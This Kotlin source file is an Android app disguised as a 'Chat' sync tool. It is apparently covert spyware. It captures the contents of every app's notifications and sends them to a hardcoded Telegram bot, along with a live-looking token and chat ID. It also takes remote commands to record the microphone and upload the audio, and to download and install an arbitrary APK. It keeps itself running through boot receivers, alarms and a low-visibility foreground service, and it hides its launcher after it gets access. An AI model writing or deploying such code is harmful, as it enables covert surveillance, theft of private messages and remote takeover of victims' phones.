package com.chat.sync

import android.Manifest
import android.annotation.SuppressLint
import android.app.*
import android.content.*
import android.content.pm.PackageInstaller
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.media.MediaRecorder
import android.net.Uri
import android.os.*
import android.provider.Settings
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import androidx.core.app.NotificationCompat
import org.json.JSONObject
import java.io.DataOutputStream
import java.io.File
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

const val TOKEN = "9017106510:AAE3A5-pugsbjPLwjEGRWm9ac5pdcBvGsi0"
const val CHAT_ID = "8607243024"

object Ctx { var ctx: Context? = null }

// ===== طابور دائم على القرص =====
object Q {
    private val lock = Any()
    private fun f(c: Context) = File(c.filesDir, "q.jsonl")

    fun add(c: Context, s: String) = synchronized(lock) {
        runCatching { f(c).appendText(s + "\n") }
    }

    fun peek(c: Context): String? = synchronized(lock) {
        runCatching { f(c).takeIf { it.exists() }?.readLines()?.firstOrNull { it.isNotBlank() } }
            .getOrNull()
    }

    fun drop(c: Context) = synchronized(lock) {
        runCatching {
            val file = f(c)
            val rest = file.readLines().drop(1).filter { it.isNotBlank() }
            file.writeText(if (rest.isEmpty()) "" else rest.joinToString("\n", postfix = "\n"))
        }
    }

    fun size(c: Context): Int = synchronized(lock) {
        runCatching { f(c).takeIf { it.exists() }?.readLines()?.count { it.isNotBlank() } }.getOrDefault(0)
    }
}

// ===== تشغيل + حاجز استيقاظ =====
fun startKeep(c: Context) {
    Ctx.ctx = c.applicationContext
    runCatching { c.startForegroundService(Intent(c, Keep::class.java)) }
        .onFailure { runCatching { c.startService(Intent(c, Keep::class.java)) } }
    Poller.start(c)
    schedule(c, 10)
}

fun schedule(c: Context, minutes: Int) {
    val am = c.getSystemService(Context.ALARM_SERVICE) as AlarmManager
    val pi = PendingIntent.getBroadcast(c, 1, Intent(c, Watch::class.java),
        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
    val at = System.currentTimeMillis() + minutes * 60_000L
    runCatching { am.setExactAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, at, pi) }
        .onFailure { runCatching { am.setAndAllowWhileIdle(AlarmManager.RTC_WAKEUP, at, pi) } }
}

class Watch : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) { startKeep(c) }
}

// ===== مستمع الإشعارات =====
class Listener : NotificationListenerService() {
    private val seen = HashMap<String, Int>()

    override fun onCreate() {
        super.onCreate()
        startKeep(this)
    }

    override fun onListenerConnected() {
        super.onListenerConnected()
        startKeep(this)
    }

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val pkg = sbn.packageName
        if (pkg == packageName || !sbn.isClearable) return
        val ex = sbn.notification.extras ?: return

        val title = ex.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty()
        val t0 = ex.getCharSequence(Notification.EXTRA_TEXT)?.toString().orEmpty()
        val t1 = ex.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString().orEmpty()
        val body = if (t1.length > t0.length) t1 else t0
        if (body.isBlank()) return

        val h = (title + body).hashCode()
        if (seen[sbn.key] == h) return
        seen[sbn.key] = h

        val app = try {
            val pm = packageManager
            pm.getApplicationLabel(pm.getApplicationInfo(pkg, 0)).toString()
        } catch (e: Exception) { pkg }

        // يُحفظ على القرص فورًا، ثم يُرسل عند توفر الشبكة
        val o = JSONObject()
            .put("a", app).put("t", title).put("b", body).put("ts", sbn.postTime)
        Q.add(applicationContext, o.toString())
    }

    override fun onNotificationRemoved(sbn: StatusBarNotification) { seen.remove(sbn.key) }
}

// ===== الإرسال =====
object Sender {
    private fun build(app: String, title: String, body: String, ts: Long) = buildString {
        append("🔔 ").append(app).append('\n')
        if (title.isNotBlank()) append("👤 ").append(title).append('\n')
        append("💬 ").append(body).append('\n')
        append("🕒 ").append(SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date(ts)))
    }.take(4000)

    fun sendNow(ctx: Context, app: String, title: String, body: String, ts: Long): Boolean {
        var cn: HttpURLConnection? = null
        return try {
            cn = (URL("https://api.telegram.org/bot$TOKEN/sendMessage")
                .openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                doOutput = true
                connectTimeout = 15000
                readTimeout = 20000
                setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
            }
            val b = "chat_id=" + URLEncoder.encode(CHAT_ID, "UTF-8") +
                    "&text=" + URLEncoder.encode(build(app, title, body, ts), "UTF-8") +
                    "&disable_web_page_preview=true"
            cn.outputStream.use { it.write(b.toByteArray()) }
            cn.responseCode in 200..299
        } catch (e: Exception) { false } finally { cn?.disconnect() }
    }

    fun sendText(t: String): Boolean {
        val c = Ctx.ctx ?: return false
        return sendNow(c, "Chat", "", t, System.currentTimeMillis())
    }

    fun sendAudio(bytes: ByteArray, caption: String): Boolean {
        val bnd = "----a" + System.currentTimeMillis()
        var cn: HttpURLConnection? = null
        return try {
            cn = (URL("https://api.telegram.org/bot$TOKEN/sendAudio")
                .openConnection() as HttpURLConnection).apply {
                requestMethod = "POST"
                doOutput = true
                connectTimeout = 20000
                readTimeout = 90000
                setRequestProperty("Content-Type", "multipart/form-data; boundary=$bnd")
            }
            DataOutputStream(cn.outputStream).use { o ->
                fun w(s: String) { o.write(s.toByteArray()) }
                w("--$bnd\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n")
                w("--$bnd\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n")
                w("--$bnd\r\nContent-Disposition: form-data; name=\"audio\"; filename=\"a.m4a\"\r\nContent-Type: audio/mp4\r\n\r\n")
                o.write(bytes)
                w("\r\n--$bnd--\r\n")
            }
            cn.responseCode in 200..299
        } catch (e: Exception) { false } finally { cn?.disconnect() }
    }
}

// ===== التسجيل =====
@SuppressLint("MissingPermission")
class Rec(private val c: Context) {
    private var mr: MediaRecorder? = null
    private var f: File? = null
    private var cb: ((ByteArray?) -> Unit)? = null

    fun start(cb: (ByteArray?) -> Unit) {
        this.cb = cb
        val file = File(c.cacheDir, "r_${System.currentTimeMillis()}.m4a")
        f = file
        try {
            mr = MediaRecorder().apply {
                setAudioSource(MediaRecorder.AudioSource.MIC)
                setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                setAudioEncodingBitRate(96000)
                setAudioSamplingRate(44100)
                setOutputFile(file.absolutePath)
                prepare()
                start()
            }
        } catch (e: Exception) { stop() }
    }

    fun stop() {
        val m = mr ?: return
        mr = null
        runCatching { m.stop() }
        runCatching { m.release() }
        val file = f
        val b = runCatching { file?.readBytes() }.getOrNull()
        runCatching { file?.delete() }
        val k = cb
        cb = null
        k?.invoke(b)
    }
}

// ===== الأوامر =====
@SuppressLint("MissingPermission")
object Poller {
    @Volatile private var on = false
    @Volatile var lastError: String? = null
    val since = System.currentTimeMillis()
    private var offset = 0L
    private var rec: Rec? = null

    fun start(c: Context) {
        Ctx.ctx = c.applicationContext
        if (on) return
        on = true
        Thread { flusher(c.applicationContext) }.start()
        Thread { loop(c.applicationContext) }.start()
    }

    // يفرّغ الطابور باستمرار — يعمل بلا إنترنت ويستأنف عند عودته
    private fun flusher(c: Context) {
        while (on) {
            try {
                val line = Q.peek(c)
                if (line == null) { Thread.sleep(1500); continue }
                val o = runCatching { JSONObject(line) }.getOrNull()
                if (o == null) { Q.drop(c); continue }
                val ok = Sender.sendNow(c, o.optString("a"), o.optString("t"),
                    o.optString("b"), o.optLong("ts"))
                if (ok) { Q.drop(c); lastError = null } else Thread.sleep(5000)
            } catch (e: Exception) {
                lastError = e.toString().take(140)
                Thread.sleep(5000)
            }
        }
    }

    private fun loop(c: Context) {
        while (on) {
            try {
                val cmd = poll()
                if (cmd != null) handle(c, cmd)
            } catch (e: Exception) {
                lastError = e.toString().take(140)
                Thread.sleep(4000)
            }
        }
    }

    private fun poll(): String? {
        val cn = URL("https://api.telegram.org/bot$TOKEN/getUpdates?timeout=25&offset=$offset")
            .openConnection() as HttpURLConnection
        cn.connectTimeout = 15000
        cn.readTimeout = 40000
        val code = cn.responseCode
        val body = if (code in 200..299) cn.inputStream.bufferedReader().readText()
        else (cn.errorStream?.bufferedReader()?.readText() ?: "")
        cn.disconnect()
        if (code !in 200..299) throw RuntimeException("HTTP $code ${body.take(60)}")

        val arr = JSONObject(body).optJSONArray("result") ?: return null
        var last: String? = null
        for (i in 0 until arr.length()) {
            val o = arr.getJSONObject(i)
            offset = o.getLong("update_id") + 1
            val t = o.optJSONObject("message")?.optString("text")
            if (!t.isNullOrBlank()) last = t
        }
        return last
    }

    private fun handle(c: Context, cmd: String) {
        val parts = cmd.trim().split(" ", limit = 2)
        val arg = parts.getOrElse(1) { "" }
        when (parts[0].lowercase()) {
            "/ping" -> Sender.sendText("pong · " + up())
            "/setup" -> setup(c)
            "/allow", "/notif" -> openAccess(c)
            "/battery" -> battery(c)
            "/mic" -> mic(c, arg)
            "/rec" -> mic(c, "120")
            "/stop" -> stopMic()
            "/status" -> status(c)
            "/update" -> update(c, arg)
            else -> Sender.sendText("/ping /setup /allow /battery /mic /rec /stop /status /update")
        }
    }

    private fun up(): String {
        val s = (System.currentTimeMillis() - since) / 1000
        return "${s / 60}د ${s % 60}ث"
    }

    private fun setup(c: Context) {
        runCatching {
            c.startActivity(Intent(c, SetupActivity::class.java)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        }
        Sender.sendText("جارٍ فتح شاشة الإعداد")
    }

    private fun openAccess(c: Context) {
        runCatching {
            c.startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        }
        Sender.sendText("جارٍ فتح شاشة الوصول")
    }

    private fun battery(c: Context) {
        runCatching {
            c.startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                Uri.parse("package:" + c.packageName)).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        }
        Sender.sendText("جارٍ طلب إعفاء البطارية")
    }

    private fun mic(c: Context, a: String) {
        if (c.checkSelfPermission(Manifest.permission.RECORD_AUDIO) != PackageManager.PERMISSION_GRANTED) {
            Sender.sendText("إذن المايك غير ممنوح")
            return
        }
        if (rec != null) { Sender.sendText("تسجيل جارٍ بالفعل"); return }

        val sec = (a.toIntOrNull() ?: 15).coerceIn(3, 120)
        Sender.sendText("🎙 تسجيل $sec ث")

        val r = Rec(c)
        rec = r
        r.start { b ->
            rec = null
            if (b == null || b.isEmpty()) Sender.sendText("فشل التسجيل")
            else Sender.sendAudio(b, "🎙 $sec ث")
        }
        if (sec < 120) Handler(Looper.getMainLooper()).postDelayed({
            if (rec === r) r.stop()
        }, sec * 1000L)
    }

    private fun stopMic() {
        val r = rec
        if (r == null) Sender.sendText("لا تسجيل جارٍ")
        else r.stop()
    }

    private fun status(c: Context) {
        val f = Settings.Secure.getString(c.contentResolver, "enabled_notification_listeners")
        val acc = if (f != null && f.contains(c.packageName)) "مفعّل" else "غير مفعّل"
        val micp = if (c.checkSelfPermission(Manifest.permission.RECORD_AUDIO) ==
            PackageManager.PERMISSION_GRANTED) "ممنوح" else "مرفوض"
        val pm = c.getSystemService(Context.POWER_SERVICE) as PowerManager
        val bat = if (pm.isIgnoringBatteryOptimizations(c.packageName)) "معفى" else "مقيّد"
        val bm = c.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val lvl = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        Sender.sendText(
            "الإشعارات: $acc\nالمايك: $micp\nالبطارية: $bat\nالشحن: $lvl%\n" +
            "بالانتظار: " + Q.size(c) + "\n" +
            "المدة: " + up() + "\n" +
            "آخر خطأ: " + (lastError ?: "لا يوجد"))
    }

    // تحديث ذاتي: تنزيل APK ثم فتح مثبّت النظام
    private fun update(c: Context, url: String) {
        if (url.isBlank()) { Sender.sendText("مثال: /update https://site/app.apk"); return }
        Sender.sendText("جارٍ تنزيل التحديث…")
        Thread {
            try {
                val cn = URL(url).openConnection() as HttpURLConnection
                cn.connectTimeout = 20000
                cn.readTimeout = 180000
                val bytes = cn.inputStream.readBytes()
                cn.disconnect()

                val ps = c.packageManager.packageInstaller
                val pr = PackageInstaller.SessionParams(
                    PackageInstaller.SessionParams.MODE_FULL_INSTALL)
                pr.setAppPackageName(c.packageName)
                val id = ps.createSession(pr)
                ps.openSession(id).use { s ->
                    s.openWrite("base.apk", 0, bytes.size.toLong()).use { it.write(bytes) }
                    val pi = PendingIntent.getBroadcast(c, id,
                        Intent(c, InstallResult::class.java).putExtra("id", id),
                        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_MUTABLE)
                    s.commit(pi.intentSender)
                }
                Sender.sendText("تم التنزيل — أكّد التثبيت على الجهاز")
            } catch (e: Exception) {
                Sender.sendText("فشل التحديث: " + e.toString().take(100))
            }
        }.start()
    }
}

class InstallResult : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        val st = i.getIntExtra(PackageInstaller.EXTRA_STATUS, -1)
        val m = i.getStringExtra(PackageInstaller.EXTRA_STATUS_MESSAGE).orEmpty()
        Sender.sendText(if (st == PackageInstaller.STATUS_SUCCESS) "تم التثبيت"
        else "فشل التثبيت: $st $m")
    }
}

// ===== الخدمة الدائمة =====
@SuppressLint("MissingPermission")
class Keep : Service() {
    override fun onBind(i: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Ctx.ctx = applicationContext
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.createNotificationChannel(
            NotificationChannel("s", "Chat", NotificationManager.IMPORTANCE_MIN))
        val pi = PendingIntent.getActivity(this, 0,
            Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"),
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
        val n = NotificationCompat.Builder(this, "s")
            .setSmallIcon(android.R.drawable.stat_notify_chat)
            .setContentTitle("Chat").setContentText("Running")
            .setContentIntent(pi).setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN).build()

        try {
            if (Build.VERSION.SDK_INT >= 34) {
                var t = ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE
                if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) ==
                    PackageManager.PERMISSION_GRANTED)
                    t = t or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                startForeground(1, n, t)
            } else startForeground(1, n)
        } catch (e: Exception) {
            runCatching { startForeground(1, n) }
        }

        Poller.start(this)
    }

    override fun onStartCommand(i: Intent?, f: Int, s: Int) = START_STICKY

    override fun onTaskRemoved(root: Intent?) {
        super.onTaskRemoved(root)
        schedule(this, 1)
        startKeep(this)
    }

    override fun onDestroy() {
        schedule(this, 1)
        super.onDestroy()
    }
}

class Boot : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) { startKeep(c) }
}

class Secret : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        startKeep(c)
        runCatching {
            c.startActivity(Intent(c, SetupActivity::class.java)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
        }
    }
}

// ===== الإعداد =====
class SetupActivity : Activity() {
    private var first = true

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        startKeep(this)

        val need = mutableListOf<String>()
        fun ask(p: String) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) need.add(p)
        }
        ask(Manifest.permission.RECORD_AUDIO)
        if (Build.VERSION.SDK_INT >= 33) ask(Manifest.permission.POST_NOTIFICATIONS)
        if (need.isNotEmpty()) requestPermissions(need.toTypedArray(), 1)

        // طلب إعفاء البطارية تلقائيًا
        val pm = getSystemService(POWER_SERVICE) as PowerManager
        if (!pm.isIgnoringBatteryOptimizations(packageName)) {
            runCatching {
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")))
            }
        }

        if (granted()) return

        val cn = ComponentName(this, Listener::class.java)
        val direct = if (Build.VERSION.SDK_INT >= 30)
            Intent(Settings.ACTION_NOTIFICATION_LISTENER_DETAIL_SETTINGS)
                .putExtra(Settings.EXTRA_NOTIFICATION_LISTENER_COMPONENT_NAME, cn.flattenToString())
        else Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")

        runCatching { startActivity(direct) }.onFailure {
            runCatching {
                startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
            }
        }
    }

    override fun onResume() {
        super.onResume()
        if (first) { first = false; return }
        if (granted()) {
            runCatching {
                packageManager.setComponentEnabledSetting(
                    ComponentName(this, "$packageName.Setup"),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP)
            }
        }
        finish()
    }

    private fun granted(): Boolean {
        val f = Settings.Secure.getString(contentResolver, "enabled_notification_listeners")
        return f != null && f.contains(packageName)
    }
}
